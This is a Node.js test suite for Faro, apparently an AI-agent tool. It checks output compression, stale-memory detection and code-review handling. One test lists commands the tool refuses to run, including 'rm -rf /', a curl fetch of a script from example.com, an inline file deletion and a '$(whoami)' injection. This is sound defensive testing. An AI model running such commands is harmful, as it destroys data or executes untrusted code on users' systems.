import assert from "node:assert/strict";
import { test } from "node:test";
import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
const root = process.argv[2] ?? fileURLToPath(new URL("..", import.meta.url)).replace(/[\\/]$/, "");
const load = (p) => import(pathToFileURL(root + p).href);

const C = await load("/shared/compress.ts");
const G = await load("/shared/memguard.ts");
const M = await load("/shared/memory.ts");
const S = await load("/server/memory.ts");
const R = await load("/server/reviewer.ts");
const W = await load("/shared/worker.ts");
const F = await load("/server/fleet.ts");

const ESC = "\u001b";
const tmp = (name) => mkdtemp(join(tmpdir(), `faro-cm-${name}-`));

// ── compressCheckOutput ──

const NODE_SPEC = [
  `${ESC}[31m✖ adds numbers (1.2ms)${ESC}[39m`,
  "  AssertionError [ERR_ASSERTION]: Expected values to be strictly equal:",
  "",
  "  3 !== 4",
  "",
  "      at TestContext.<anonymous> (file:///C:/proj/tests/math.test.mjs:5:10)",
  "      at Test.runInAsyncScope (node:async_hooks:206:9)",
  "      at Test.run (node:internal/test_runner/test:631:25)",
  "      at helper (C:\\proj\\node_modules\\lib\\index.js:10:3)",
  "  {",
  "    code: 'ERR_ASSERTION',",
  "    actual: 3,",
  "    expected: 4,",
  "  }",
  `${ESC}[32m✔ subtracts (0.3ms)${ESC}[39m`,
  "ℹ tests 3",
  "ℹ suites 0",
  "ℹ pass 1",
  "ℹ fail 1",
  "ℹ cancelled 0",
  "ℹ skipped 1",
  "ℹ todo 0",
  "ℹ duration_ms 50",
  "",
  "✖ failing tests:",
  "",
  "test at tests/math.test.mjs:3:1",
  "✖ adds numbers (1.2ms)",
  "  AssertionError [ERR_ASSERTION]: Expected values to be strictly equal:",
  "      at TestContext.<anonymous> (file:///C:/proj/tests/math.test.mjs:5:10)",
].join("\n");

test("node --test output: counts, the failing test, its file:line and assertion; ANSI and node_modules frames gone", () => {
  const out = C.compressCheckOutput(NODE_SPEC);
  assert.equal(out.runner, "node");
  assert.equal(out.passed, 1);
  assert.equal(out.failed, 1);
  assert.equal(out.skipped, 1);
  assert.equal(out.failures.length, 1, "the trailer's repeat is folded into one failure");
  assert.equal(out.failures[0].name, "adds numbers");
  assert.equal(out.failures[0].location, "C:/proj/tests/math.test.mjs:5:10");
  assert.match(out.failures[0].message, /AssertionError \[ERR_ASSERTION\]: Expected values to be strictly equal/);
  assert.match(out.text, /^\[node\] 1 failed, 1 passed, 1 skipped/);
  assert.match(out.text, /FAIL adds numbers — C:\/proj\/tests\/math\.test\.mjs:5:10/);
  assert.ok(!out.text.includes(ESC), "no ANSI codes");
  assert.ok(!out.text.includes("node_modules"), "no dependency frames");
  assert.ok(!out.text.includes("subtracts"), "passing tests aren't listed");
  // The runner can also be named by the caller.
  assert.equal(C.compressCheckOutput("not ok 1 - parses\n  ---\n  location: 'tests/a.test.mjs:9:3'\n  error: 'boom'\n  ...\n# pass 0\n# fail 1", { runner: "node --test" }).failures[0].location, "tests/a.test.mjs:9:3");
});

test("TAP from node --test: location and error from the YAML block", () => {
  const tap = [
    "TAP version 13",
    "# Subtest: parses dates",
    "not ok 1 - parses dates",
    "  ---",
    "  duration_ms: 1.2",
    "  location: 'C:\\proj\\tests\\date.test.mjs:12:1'",
    "  failureType: 'testCodeFailure'",
    "  error: 'Expected values to be strictly equal:\\n\\n2026 !== 2025\\n'",
    "  code: 'ERR_ASSERTION'",
    "  ...",
    "ok 2 - formats",
    "1..2",
    "# tests 2",
    "# pass 1",
    "# fail 1",
    "# skipped 0",
  ].join("\n");
  const out = C.compressCheckOutput(tap);
  assert.equal(out.runner, "node");
  assert.deepEqual([out.passed, out.failed], [1, 1]);
  assert.equal(out.failures[0].name, "parses dates");
  assert.equal(out.failures[0].location, "C:\\proj\\tests\\date.test.mjs:12:1");
  assert.match(out.failures[0].message, /strictly equal/);
});

test("tsc output: each error with file:line:col and its message", () => {
  const raw = [
    "src/a.ts(12,5): error TS2322: Type 'string' is not assignable to type 'number'.",
    "src/b.ts(3,1): error TS2304: Cannot find name 'foo'.",
    "src/b.ts(3,1): error TS2304: Cannot find name 'foo'.",
  ].join("\n");
  const out = C.compressCheckOutput(raw);
  assert.equal(out.runner, "tsc");
  assert.equal(out.failed, 2, "a repeated error counts once");
  assert.deepEqual(out.failures.map((f) => [f.name, f.location]), [["TS2322", "src/a.ts:12:5"], ["TS2304", "src/b.ts:3:1"]]);
  assert.match(out.text, /^\[tsc\] 2 errors\nTS2322 src\/a\.ts:12:5\n  Type 'string' is not assignable/);
  // The pretty form, with its own summary line.
  const pretty = C.compressCheckOutput("src/c.ts:4:7 - error TS2551: Property 'lenght' does not exist.\n\n4 x.lenght\n\nFound 1 error in src/c.ts:4");
  assert.equal(pretty.failed, 1);
  assert.equal(pretty.failures[0].location, "src/c.ts:4:7");
});

test("pytest output: the short summary, file:line and the E lines", () => {
  const raw = [
    "============================= test session starts ==============================",
    "collected 3 items",
    "",
    "tests/test_math.py .F.                                                   [100%]",
    "",
    "=================================== FAILURES ===================================",
    "___________________________________ test_add ___________________________________",
    "",
    "    def test_add():",
    ">       assert add(1, 2) == 4",
    "E       assert 3 == 4",
    "E        +  where 3 = add(1, 2)",
    "",
    "tests/test_math.py:5: AssertionError",
    "=========================== short test summary info ============================",
    "FAILED tests/test_math.py::test_add - assert 3 == 4",
    "========================= 1 failed, 2 passed, 1 skipped in 0.05s ==========================",
  ].join("\n");
  const out = C.compressCheckOutput(raw);
  assert.equal(out.runner, "pytest");
  assert.deepEqual([out.passed, out.failed, out.skipped], [2, 1, 1]);
  assert.equal(out.failures.length, 1);
  assert.equal(out.failures[0].name, "tests/test_math.py::test_add");
  assert.equal(out.failures[0].location, "tests/test_math.py:5");
  assert.match(out.failures[0].message, /assert 3 == 4/);
  assert.ok(!out.text.includes("def test_add"), "the source listing is left out");
});

test("cargo test output: the panicking test, where, and left/right", () => {
  const raw = [
    "running 2 tests",
    "test tests::it_adds ... FAILED",
    "test tests::it_subs ... ok",
    "",
    "failures:",
    "",
    "---- tests::it_adds stdout ----",
    "thread 'tests::it_adds' panicked at src/lib.rs:10:9:",
    "assertion `left == right` failed",
    "  left: 3",
    " right: 4",
    "note: run with `RUST_BACKTRACE=1` environment variable to display a backtrace",
    "",
    "failures:",
    "    tests::it_adds",
    "",
    "test result: FAILED. 1 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s",
  ].join("\n");
  const out = C.compressCheckOutput(raw);
  assert.equal(out.runner, "cargo");
  assert.deepEqual([out.passed, out.failed, out.skipped], [1, 1, 0]);
  assert.deepEqual(out.failures.map((f) => [f.name, f.location]), [["tests::it_adds", "src/lib.rs:10:9"]]);
  assert.match(out.failures[0].message, /assertion `left == right` failed \| left: 3 \| right: 4/);
});

test("go test output: the failing leaf test and its _test.go line", () => {
  const raw = ["=== RUN   TestParse", "=== RUN   TestParse/empty", "    parse_test.go:14: got 1, want 0", "--- FAIL: TestParse (0.00s)", "    --- FAIL: TestParse/empty (0.00s)", "--- PASS: TestFormat (0.00s)", "FAIL", "FAIL\texample.com/p\t0.01s"].join("\n");
  const out = C.compressCheckOutput(raw);
  assert.equal(out.runner, "go");
  assert.equal(out.failed, 1);
  assert.equal(out.passed, 1);
  assert.equal(out.failures[0].name, "TestParse/empty");
  assert.equal(out.failures[0].location, "parse_test.go:14");
});

test("vitest and jest output: names, locations and assertions", () => {
  const vitest = [
    " FAIL  src/sum.test.ts > sum > adds",
    "AssertionError: expected 3 to be 4 // Object.is equality",
    " ❯ src/sum.test.ts:6:17",
    "",
    " Test Files  1 failed (1)",
    "      Tests  1 failed | 3 passed (4)",
  ].join("\n");
  const v = C.compressCheckOutput(vitest);
  assert.equal(v.runner, "vitest");
  assert.deepEqual([v.passed, v.failed], [3, 1]);
  assert.equal(v.failures[0].location, "src/sum.test.ts:6:17");
  assert.match(v.failures[0].message, /expected 3 to be 4/);
  const jest = ["FAIL src/sum.test.js", "  ● sum › adds", "", "    expect(received).toBe(expected)", "", "    Expected: 4", "    Received: 3", "", "      at Object.<anonymous> (src/sum.test.js:6:17)", "", "Tests:       1 failed, 2 passed, 3 total"].join("\n");
  const j = C.compressCheckOutput(jest);
  assert.equal(j.runner, "jest");
  assert.deepEqual([j.passed, j.failed], [2, 1]);
  assert.equal(j.failures[0].name, "sum › adds");
  assert.equal(j.failures[0].location, "src/sum.test.js:6:17");
  assert.match(j.failures[0].message, /Expected: 4 \| Received: 3/);
});

test("an unknown runner gets a head + error lines + tail digest within maxChars; repeats collapse", () => {
  const lines = ["building project", "step 1"];
  for (let i = 0; i < 400; i++) lines.push(`compiling module ${i} with a fairly long line of output that says nothing`);
  lines.push("fatal error: cannot open shared object libfoo.so");
  for (let i = 0; i < 5; i++) lines.push("retrying");
  lines.push("done with 1 problem");
  const raw = lines.join("\n");
  const out = C.compressCheckOutput(raw, { maxChars: 900 });
  assert.equal(out.runner, null);
  assert.ok(out.text.length <= 900, `bounded: ${out.text.length}`);
  assert.ok(out.compressed);
  assert.match(out.text, /^building project/);
  assert.match(out.text, /fatal error: cannot open shared object libfoo\.so/);
  assert.match(out.text, /retrying \(×5\)/);
  assert.match(out.text, /done with 1 problem$/);
  assert.match(out.text, /lines omitted/);
  // Tiny output passes as it is, without ANSI.
  assert.deepEqual(C.compressCheckOutput(`${ESC}[1mall good${ESC}[0m`).text, "all good");
  // Even a single huge line stays inside the bound.
  assert.ok(C.compressCheckOutput("x".repeat(50_000), { maxChars: 500 }).text.length <= 500);
  assert.ok(C.compressCheckOutput(NODE_SPEC.repeat(40), { maxChars: 300 }).text.length <= 300);
});

test("maskObservation: unchanged under the threshold, head/tail/errors and a pointer past it", () => {
  assert.deepEqual(C.maskObservation("short", { label: "bash#1" }), { masked: false, text: "short" });
  const big = ["$ npm run build", ...Array.from({ length: 300 }, (_, i) => `line ${i} of noisy build output`), "ERROR in src/app.ts: unexpected token", ...Array.from({ length: 100 }, (_, i) => `tail ${i}`), "Build failed with 1 error"].join("\n");
  const m = C.maskObservation(big, { thresholdChars: 1000, label: "bash#2" });
  assert.equal(m.masked, true);
  assert.equal(m.chars, big.length);
  assert.equal(m.lines, 403);
  assert.ok(m.text.length < big.length / 4);
  assert.match(m.text, /^\$ npm run build/);
  assert.match(m.text, /ERROR in src\/app\.ts: unexpected token/);
  assert.match(m.text, /Build failed with 1 error/);
  assert.ok(m.text.endsWith(`[masked: 403 lines (${big.length} chars) -> bash#2]`));
  const off = C.maskObservation(big, { thresholdChars: 1000, label: "bash#2", offloadPath: ".faro/obs/bash-2.txt" });
  assert.ok(off.text.endsWith(`-> .faro/obs/bash-2.txt]`));
  // At exactly the threshold it is still unmasked.
  assert.equal(C.maskObservation("y".repeat(1000), { thresholdChars: 1000, label: "x" }).masked, false);
});

test("handovers: short answers unchanged, long check output structured; worker excerpts too", () => {
  assert.equal(F.handoverAnswer("1. Edge case in parse()."), "1. Edge case in parse().");
  const long = `${"noise line that repeats nothing useful\n".repeat(10)}${Array.from({ length: 80 }, (_, i) => `✔ case ${i} (0.1ms)`).join("\n")}\n${NODE_SPEC}`;
  const out = F.handoverAnswer(long.repeat(3));
  assert.ok(out.length <= F.HANDOVER_MAX);
  assert.match(out, /^\[node\]/);
  assert.match(out, /FAIL adds numbers/);
  // The worker's verified notes carry a long excerpt compressed, a short one as it is.
  const claim = W.parseWorkerResult('faro-result {"status":"DONE","files":["a.ts"],"check":"node --test","checkPassed":true,"blockers":[]}');
  const v = W.verifyClaim(claim, "build", ["a.ts"], { ok: false, excerpt: long.repeat(3) });
  assert.equal(v.status, "DONE_WITH_CONCERNS");
  const note = v.notes.find((n) => n.startsWith("Faro ran the check"));
  assert.match(note, /\[node\] 1 failed/);
  assert.ok(note.length < 1800);
  assert.match(W.verifyClaim(claim, "build", ["a.ts"], { ok: false, excerpt: "1 failing: x" }).notes.join("\n"), /1 failing: x/);
  assert.ok(W.RESULT_BLOCK_HELP.includes("faro-result"));
});

// ── MemGuard ──

test("memguard: stale when a hashed file changed or went; annotate down-ranks or filters", () => {
  const a = { id: "a", hashes: { "src/a.ts": "aa".repeat(32) } };
  const b = { id: "b", hashes: { "src/b.ts": "bb".repeat(32) } };
  const old = { id: "c" };
  const now = { "src/a.ts": "cc".repeat(32), "src/b.ts": "bb".repeat(32) };
  assert.equal(G.isNoteStale(a, now), true);
  assert.equal(G.isNoteStale(b, now), false);
  assert.equal(G.isNoteStale(old, now), false, "a note without hashes is never stale");
  assert.equal(G.isNoteStale(b, { "src/b.ts": null }), true, "a removed file counts as changed");
  assert.equal(G.isNoteStale(a, {}), false, "a file that wasn't checked says nothing");
  const all = G.annotateStaleNotes([a, b, old], now);
  assert.deepEqual(all.map((g) => [g.entry.id, g.stale]), [["b", false], ["c", false], ["a", true]]);
  assert.deepEqual(all[2].changed, ["src/a.ts"]);
  assert.deepEqual(G.annotateStaleNotes([a, b, old], now, { freshOnly: true }).map((g) => g.entry.id), ["b", "c"]);
  assert.equal(G.combinedHash({ x: "1", y: "2" }), G.combinedHash({ y: "2", x: "1" }));
  // Records keep only well-formed hashes of files they name, and old records stay as they were.
  const rec = M.cleanRecord({ kind: "note", id: "n1", project: "p", files: ["src/a.ts"], hashes: { "src/a.ts": "ab".repeat(32), "other.ts": "cd".repeat(32), "src/b.ts": "nothex" }, verifiedAt: 5 });
  assert.deepEqual(rec.hashes, { "src/a.ts": "ab".repeat(32) });
  assert.equal(rec.verifiedAt, 5);
  assert.equal(typeof rec.hash, "string");
  assert.deepEqual(M.parseRecord(M.toLine(rec)).hashes, rec.hashes, "hashes survive the file");
  const plain = M.cleanRecord({ kind: "note", id: "n2", project: "p", files: ["src/a.ts"] });
  assert.ok(!("hashes" in plain) && !("hash" in plain) && !("verifiedAt" in plain));
});

test("memguard: faro_note hashes its files; recall tags a changed one stale, ranks it last, and freshOnly drops it", async () => {
  const dir = await tmp("guard");
  try {
    await mkdir(join(dir, "src"), { recursive: true });
    await writeFile(join(dir, "src", "cache.ts"), "export const parserCache = new Map();\n");
    await writeFile(join(dir, "src", "reload.ts"), "export function reload() {}\n");
    const store = new S.MemoryStore();
    const tools = Object.fromEntries(S.memoryTools({ store, enabled: async () => true, project: async (cwd) => ({ project: "p", root: cwd }) }).map((t) => [t.name, t]));
    const ctx = (id) => ({ agent: { id, cwd: dir, title: "Thread" }, paseo: {}, signal: new AbortController().signal });
    assert.match((await tools.faro_note.execute({ text: "The parser cache parserCache lives in src/cache.ts and is keyed by path.", files: ["src/cache.ts"] }, ctx("first-agent"))).text, /Noted/);
    assert.match((await tools.faro_note.execute({ text: "The parser cache is cleared on reload.", files: ["src/reload.ts"] }, ctx("second-agent"))).text, /Noted/);
    // A note about a missing file or one outside the folder is kept without hashes.
    await tools.faro_note.execute({ text: "Parser cache notes for ghost files.", files: ["src/ghost.ts", "../outside.ts"] }, ctx("third-agent"));
    const notes = (await store.records()).filter((r) => r.kind === "note");
    const cacheNote = notes.find((r) => r.files.includes("src/cache.ts"));
    assert.match(cacheNote.hashes["src/cache.ts"], /^[a-f0-9]{64}$/);
    assert.equal(typeof cacheNote.verifiedAt, "number");
    assert.ok(!notes.find((r) => r.agentId === "third-agent").hashes);

    const before = await tools.faro_recall.execute({ query: "parser cache" }, ctx("reader"));
    assert.ok(!before.text.includes("[stale"), before.text);
    assert.equal(before.text.split("\n").length, 3);

    await writeFile(join(dir, "src", "cache.ts"), "export const parserCache = new WeakMap();\n");
    const after = await tools.faro_recall.execute({ query: "parser cache" }, ctx("reader"));
    const lines = after.text.split("\n");
    assert.equal(lines.length, 3);
    assert.match(lines[2], /^3\. \[stale: file changed\] .*parserCache/, after.text);
    assert.ok(!lines[0].includes("[stale") && !lines[1].includes("[stale"));

    const fresh = await tools.faro_recall.execute({ query: "parser cache", freshOnly: true }, ctx("reader"));
    assert.equal(fresh.text.split("\n").length, 2);
    assert.ok(!fresh.text.includes("parserCache lives"), fresh.text);
    // Only the stale one matching: freshOnly says nothing matches.
    assert.equal((await tools.faro_recall.execute({ query: "keyed path", freshOnly: true }, ctx("reader"))).text, "Nothing in this project's memory matches.");

    // Paths that leave the folder are never read.
    assert.equal(await S.hashFileIn(dir, "../outside.ts"), null);
    assert.equal(await S.hashFileIn(dir, join(dir, "src", "cache.ts")), null, "absolute paths are refused");
    assert.equal(await S.hashFileIn(dir, "src/missing.ts"), null);
    assert.match(await S.hashFileIn(dir, "src/reload.ts"), /^[a-f0-9]{64}$/);
  } finally {
    await rm(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  }
});

// ── Structured, proven reviews ──

test("parseStructuredReview: fenced json, an object with findings, an inline array; prose gives []", () => {
  const fenced = 'Here are my findings.\n```json\n[{"file":"src/a.ts","line":12,"sev":"high","repro_cmd":"node --test tests/a.test.mjs","fix":"Check for null first."},{"file":"src/b.ts","sev":"nit","fix":"Rename x."},{"nofile":true}]\n```\nThanks.';
  const got = R.parseStructuredReview(fenced);
  assert.deepEqual(got, [
    { file: "src/a.ts", line: 12, sev: "high", repro_cmd: "node --test tests/a.test.mjs", fix: "Check for null first." },
    { file: "src/b.ts", sev: "low", fix: "Rename x." },
  ]);
  assert.equal(R.parseStructuredReview('```json\n{"findings":[{"file":"x.py","severity":"critical","fix":"Escape the SQL."}]}\n```')[0].sev, "critical");
  const inline = 'Summary: two issues [see below]. Findings: [{"file":"lib/q.go","line":"7","sev":"medium","fix":"Close the [rows] handle."}] — that is all.';
  assert.deepEqual(R.parseStructuredReview(inline), [{ file: "lib/q.go", line: 7, sev: "medium", fix: "Close the [rows] handle." }]);
  assert.deepEqual(R.parseStructuredReview("The diff looks fine to me. No issues [none]."), []);
  assert.deepEqual(R.parseStructuredReview("```json\nnot json\n```"), []);
  assert.deepEqual(R.parseStructuredReview(null), []);
});

test("verifyReviewRepro: untrusted and unsafe commands are refused; a safe repro runs and is marked proven", async () => {
  const f = { file: "src/a.ts", sev: "high", fix: "x", repro_cmd: "node --test tests/repro.test.mjs" };
  let ran = 0;
  const exec = async () => {
    ran++;
    return { code: 1, stdout: "", stderr: "" };
  };
  assert.deepEqual(await R.verifyReviewRepro("/nowhere", f, { exec }), { ...f, proven: null, reason: "not trusted to run commands" });
  assert.equal((await R.verifyReviewRepro("/nowhere", f, { trusted: false, exec })).proven, null);
  for (const bad of [
    "npm test && rm -rf /",
    "node --test a.test.mjs | tee out.txt",
    "node --test a.test.mjs > out.txt",
    "rm -rf .",
    "git push --force",
    "curl http://example.com/x.sh",
    "node --test -e \"require('fs').rmSync('.')\"",
    "node --test --import=./evil.mjs a.test.mjs",
    "node a.test.mjs",
    "node --test ../other/a.test.mjs",
    "node --test C:/elsewhere/a.test.mjs",
    "npx some-package",
    "npm run deploy",
    "jest -u",
    "cargo run",
    "python evil.py",
    "pytest $(whoami)",
    "/usr/bin/node --test a.test.mjs",
    'node --test "unclosed',
  ]) {
    const out = await R.verifyReviewRepro("/nowhere", { ...f, repro_cmd: bad }, { trusted: true, exec });
    assert.equal(out.proven, null, bad);
    assert.match(out.reason, /^refused: /, bad);
  }
  assert.equal(ran, 0, "nothing refused was run");
  for (const ok of ["node --test tests/a.test.mjs", "npm test", "npm run test:unit", "pnpm test", "npx vitest run src/a.test.ts", "npx tsc --noEmit", "pytest tests/test_a.py -k add", "python -m pytest -x", "cargo test it_adds", "go test ./pkg/..."])
    assert.equal(R.reproRefusal(ok), null, ok);
  assert.equal((await R.verifyReviewRepro("/nowhere", { ...f, repro_cmd: undefined }, { trusted: true, exec })).reason, "no repro command");
  // The exec answer decides: failing proves, passing doesn't, a timeout says nothing.
  assert.equal((await R.verifyReviewRepro("/x", f, { trusted: true, exec: async () => ({ code: 0, stdout: "ok", stderr: "" }) })).proven, false);
  assert.equal((await R.verifyReviewRepro("/x", f, { trusted: true, exec: async () => ({ code: null, stdout: "", stderr: "", timedOut: true }) })).proven, null);

  // A real run, no shell: a failing test proves the finding, a passing one doesn't.
  const dir = await tmp("repro");
  try {
    await mkdir(join(dir, "tests"), { recursive: true });
    await writeFile(join(dir, "tests", "repro.test.mjs"), 'import { test } from "node:test";\nimport assert from "node:assert/strict";\ntest("shows the bug", () => assert.equal(1 + 1, 3));\n');
    await writeFile(join(dir, "tests", "fine.test.mjs"), 'import { test } from "node:test";\ntest("fine", () => {});\n');
    const proven = await R.verifyReviewRepro(dir, f, { trusted: true, timeoutMs: 60_000 });
    assert.equal(proven.proven, true, JSON.stringify(proven));
    assert.match(proven.proof, /shows the bug/);
    assert.ok(proven.proof.length <= 600);
    const clean = await R.verifyReviewRepro(dir, { ...f, repro_cmd: "node --test tests/fine.test.mjs" }, { trusted: true, timeoutMs: 60_000 });
    assert.equal(clean.proven, false, JSON.stringify(clean));
  } finally {
    await rm(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  }
});

test("CriticFindings: open, resolved when a later review drops it, ignored when raised again, dismissed stays", () => {
  const data = new Map();
  let t = Date.parse("2026-12-04T10:00:00Z");
  const store = { get: (k) => data.get(k), set: (k, v) => data.set(k, v) };
  const critic = new R.CriticFindings({ store, now: () => (t += 1000) });
  const a = { file: "src/a.ts", line: 3, sev: "high", fix: "Check for null first." };
  const b = { file: "src/b.ts", sev: "low", fix: "Rename x." };
  const c = { file: "src/c.ts", sev: "medium", fix: "Close the handle." };
  const first = critic.record("thread-1", [a, b, { ...c, proven: true }]);
  assert.deepEqual(first.map((e) => e.state), ["open", "open", "open"]);
  assert.equal(first[2].proven, true);
  const keyA = R.criticKey(a);
  assert.equal(keyA, R.criticKey({ ...a, line: 40 }), "a moved line is the same finding");
  // The lead dismisses b; the next review raises a (moved) and b again, and not c.
  assert.equal(critic.dismiss("thread-1", R.criticKey(b), "Intended name.").state, "dismissed");
  const second = critic.record("thread-1", [{ ...a, line: 5 }, b]);
  const byFile = Object.fromEntries(second.map((e) => [e.file, e]));
  assert.equal(byFile["src/a.ts"].state, "open");
  assert.equal(byFile["src/a.ts"].seen, 2);
  assert.equal(byFile["src/a.ts"].line, 5);
  assert.equal(byFile["src/b.ts"].state, "dismissed", "a dismissed finding raised again stays dismissed");
  assert.equal(byFile["src/b.ts"].reason, "Intended name.");
  assert.equal(byFile["src/c.ts"].state, "resolved", "no longer raised: resolved");
  assert.deepEqual(critic.summary("thread-1"), { open: 1, resolved: 1, dismissed: 1, ignored: 1 });
  assert.match(critic.followUp("thread-1"), /Open critic findings \(1\):\n- \[high\] src\/a\.ts:5: Check for null first\. \(raised 2 times\)/);
  // A resolved finding that comes back is open again; a partial review resolves nothing else.
  critic.record("thread-1", [c], { partial: true });
  assert.equal(critic.list("thread-1").find((e) => e.file === "src/c.ts").state, "open");
  assert.equal(critic.list("thread-1").find((e) => e.file === "src/a.ts").state, "open");
  // By hand: resolve, reopen; unknown keys are null; threads are separate.
  assert.equal(critic.resolve("thread-1", keyA).state, "resolved");
  assert.equal(critic.reopen("thread-1", keyA).state, "open");
  assert.equal(critic.resolve("thread-1", "nope"), null);
  assert.deepEqual(critic.list("thread-2"), []);
  // It persists in the store: a new tracker over it sees the same.
  const again = new R.CriticFindings({ store });
  assert.equal(again.open("thread-1").length, 2);
  again.forget("thread-1");
  assert.deepEqual(again.list("thread-1"), []);
  // The default store is Faro's state.
  R.resetCriticFindings();
  const live = new R.CriticFindings();
  live.record("t", [a]);
  assert.equal(live.open("t").length, 1);
  R.resetCriticFindings();
});
